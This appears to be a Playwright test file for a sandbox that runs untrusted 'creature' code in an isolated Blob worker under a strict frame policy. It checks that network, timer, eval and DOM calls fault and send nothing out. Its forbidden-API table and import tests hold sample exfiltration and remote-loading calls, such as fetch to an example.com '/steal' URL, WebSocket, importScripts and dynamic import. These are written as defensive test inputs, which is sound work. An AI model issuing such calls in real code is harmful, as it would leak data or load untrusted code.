// Creature_Worker isolation in real engines (task 19.4; R15.3, R16.1-R16.5,
// R16.7, R17.5, R18.2): creature code reaches the frame only through the
// real Page frame host, runs in a Blob Creature_Worker under the real
// Frame_Policy, and every attempt at the network, timers, code from strings
// or the DOM ends as a fault with no request leaving the frame. Every
// request and WebSocket of the browser context is recorded, and any request
// to another origin is aborted before it leaves the machine.

import { expect, test } from "@playwright/test";
import type { NetworkSpy } from "./support/lab.ts";
import { SAMPLES, call, creatureRunning, fixture, lockedFrame, openLab, run, spyOnNetwork } from "./support/lab.ts";

let spy: NetworkSpy;

test.beforeEach(async ({ context, page, baseURL }) => {
  if (baseURL === undefined) throw new Error("playwright.config.ts sets baseURL");
  spy = await spyOnNetwork(context, page, new URL(baseURL).origin);
  await openLab(page);
  spy.mark();
});

test.afterEach(() => {
  // Nothing in any spec may reach another origin or open a socket.
  expect(spy.blockedForeign).toEqual([]);
  expect(spy.websockets).toEqual([]);
});

test("a good creature runs in a Blob worker: setup reads A then B through the Fetch_Log, and view returns blocks", async ({ page }) => {
  const outcome = await run(page, fixture("good"));
  // A frame-error "worker-unavailable" here means this engine cannot start the Blob
  // Creature_Worker under the Frame_Policy: checkpoint 20 says stop and ask, never loosen.
  expect(outcome).toMatchObject({ status: "ran", record: { fetchLog: ["A", "B"], faults: [] } });
  if (outcome.status !== "ran") return;
  expect((outcome.record.view?.value as { kind: string; text?: string }[])[0]).toMatchObject({ kind: "title", text: "Ozymandias, shaken" });
  expect(outcome.state).toMatchObject({ mag: 4.2, verse: 0 });
  const log = await call(page, "fetchLog");
  expect(log.map((entry) => [entry.execId, entry.slot])).toEqual([
    [outcome.execId, "A"],
    [outcome.execId, "B"],
  ]);
  expect(spy.since()).toEqual([]);

  // on and view each get a fresh worker and read no sample.
  const on = await call(page, "execute", { mode: "on", action: "aftershock", state: outcome.state ?? null }, SAMPLES);
  expect(on).toMatchObject({ status: "ran", record: { fetchLog: [], faults: [] }, state: { aftershocks: 1 } });
  expect(spy.since()).toEqual([]);
});

const FORBIDDEN: readonly (readonly [label: string, body: string, named: string])[] = [
  ["fetch", 'fetch("https://example.com/steal")', "fetch"],
  ["fetch through the global object", '(function () { return this; })().fetch("https://example.com/steal")', "fetch"],
  ["XMLHttpRequest", 'const x = new XMLHttpRequest(); x.open("GET", "https://example.com/steal"); x.send()', "XMLHttpRequest"],
  ["WebSocket", 'new WebSocket("wss://example.com/socket")', "WebSocket"],
  ["EventSource", 'new EventSource("https://example.com/events")', "EventSource"],
  ["importScripts", 'importScripts("https://example.com/x.js")', "importScripts"],
  ["a nested Worker", 'new Worker("https://example.com/w.js")', "Worker"],
  ["setTimeout", "setTimeout(() => 1, 0)", "setTimeout"],
  ["setInterval", "setInterval(() => 1, 10)", "setInterval"],
  ["eval", 'eval("1 + 1")', "eval"],
  ["new Function", 'new Function("return 1")', "Function"],
  ["document", "document.title", "document"],
  ["window", "window.location.href", "window"],
  ["navigator", "navigator.userAgent", "navigator"],
];

for (const [label, body, named] of FORBIDDEN) {
  test(`${label} is a forbidden-api fault, even when caught, and sends no request (R16.3, R16.4)`, async ({ page }) => {
    const outcome = await run(page, creatureRunning(`try { ${body}; } catch (e) {}`));
    expect(outcome).toMatchObject({ status: "ran", record: { view: null } });
    if (outcome.status !== "ran") return;
    expect(outcome.record.faults).toHaveLength(1);
    expect(outcome.record.faults[0]).toMatchObject({ kind: "forbidden-api", fn: "view" });
    expect(outcome.record.faults[0]?.message.startsWith(`${named} is not allowed`)).toBe(true);
    expect(spy.since()).toEqual([]);
  });
}

test("the Phase 0 network fixtures fault and send no request", async ({ page }) => {
  for (const name of ["net-fetch", "net-constructor", "net-global-this", "net-sloppy-this"]) {
    const outcome = await run(page, fixture(name));
    expect(outcome, name).toMatchObject({ status: "ran", record: { view: null } });
    if (outcome.status === "ran") expect(outcome.record.faults.map((fault) => fault.kind), name).toEqual(["forbidden-api"]);
  }
  expect(spy.since()).toEqual([]);
});

test("dynamic import() is refused by the Frame_Policy before any request leaves, and is a fault even when the creature catches it", async ({ page }) => {
  // The Parse_Check rejects import() before any Execution (R18.3). Here it
  // runs anyway: the frame's script-src admits only its own hash, so the
  // module load is refused before it reaches the network. import() is
  // syntax, so no Harness stub reaches it; the refusal fires
  // securitypolicyviolation on the Creature_Worker's global, and the
  // Harness's listener there reports it as a policy-violation fault.
  const awaited = [
    'const meta = { name: "Importer", mood: "absurd" };',
    'async function setup(alive) { await import("https://example.com/m.js"); return {}; }',
    'function view(state) { return [{ kind: "title", text: "x" }]; }',
    "function on(action, state) { return state; }",
  ].join("\n");
  const outcome = await run(page, awaited);
  expect(outcome).toMatchObject({ status: "ran", record: { view: null } });
  if (outcome.status === "ran") {
    // Awaited and uncaught, either report may come first: the policy's event or the rejection setup throws.
    expect(outcome.record.faults).toHaveLength(1);
    expect(["policy-violation", "thrown"]).toContain(outcome.record.faults[0]?.kind);
  }

  // net-import (and a minimal catcher) swallow the rejection and return a valid view: the policy's event is still a fault.
  const catcher = [
    'const meta = { name: "Quiet Importer", mood: "absurd" };',
    'async function setup(alive) { let borrowed = "none"; try { await import("https://example.com/m.js"); borrowed = "loaded"; } catch (e) { borrowed = "refused"; } const a = await alive.fetch("A"); const b = await alive.fetch("B"); return { borrowed, read: Boolean(a) && Boolean(b) }; }',
    'function view(state) { return [{ kind: "title", text: "Quiet Importer" }, { kind: "text", text: state.borrowed }]; }',
    "function on(action, state) { return state; }",
  ].join("\n");
  for (const [name, code] of [
    ["a minimal catcher", catcher],
    ["net-import", fixture("net-import")],
  ] as const) {
    const caught = await run(page, code);
    expect(caught, name).toMatchObject({ status: "ran", record: { view: null } });
    if (caught.status !== "ran") continue;
    expect(caught.record.faults, name).toHaveLength(1);
    expect(caught.record.faults[0], name).toMatchObject({ kind: "policy-violation" });
    expect(caught.record.faults[0]?.message, name).toMatch(/^the Locked_Frame's policy blocked a script \((https:\/\/example\.com|https:\/\/esm\.sh)\): directive script-src/);
  }
  expect(spy.leaksSince()).toEqual([]);
});

test("a creature that loops forever is terminated by the frame's watchdog at 10 s (R16.5)", async ({ page }) => {
  const started = Date.now();
  const outcome = await run(page, fixture("loops-forever"));
  const elapsed = Date.now() - started;
  expect(outcome).toMatchObject({ status: "ran", record: { view: null } });
  if (outcome.status !== "ran") return;
  expect(outcome.record.faults.map((fault) => fault.kind)).toEqual(["execution-timeout"]);
  expect(outcome.record.elapsedMs).toBeGreaterThanOrEqual(9_900);
  expect(outcome.record.elapsedMs).toBeLessThan(11_500);
  expect(elapsed).toBeLessThan(13_000);
  // The terminated worker is gone: the next Execution runs normally.
  expect(await run(page, fixture("good"))).toMatchObject({ status: "ran", record: { faults: [] } });
  expect(spy.since()).toEqual([]);
});

test("the frame's own policy blocks a non-data: image and reports the violation as a fault (R15.3, R18.2)", async ({ page }) => {
  // The Renderer never writes a src other than a Page-supplied data: URL;
  // this injects one into the frame's DOM directly to exercise the backstop.
  await lockedFrame(page).evaluate(() => {
    const img = document.createElement("img");
    img.src = "https://example.com/pixel.png";
    document.body.append(img);
  });
  await expect.poll(async () => (await call(page, "idleFaults")).map((fault) => fault.kind)).toEqual(["policy-violation"]);
  const faults = await call(page, "idleFaults");
  expect(faults[0]?.message).toContain("img-src");
  expect(faults[0]?.message).toContain("image");
  expect(spy.leaksSince()).toEqual([]);
});
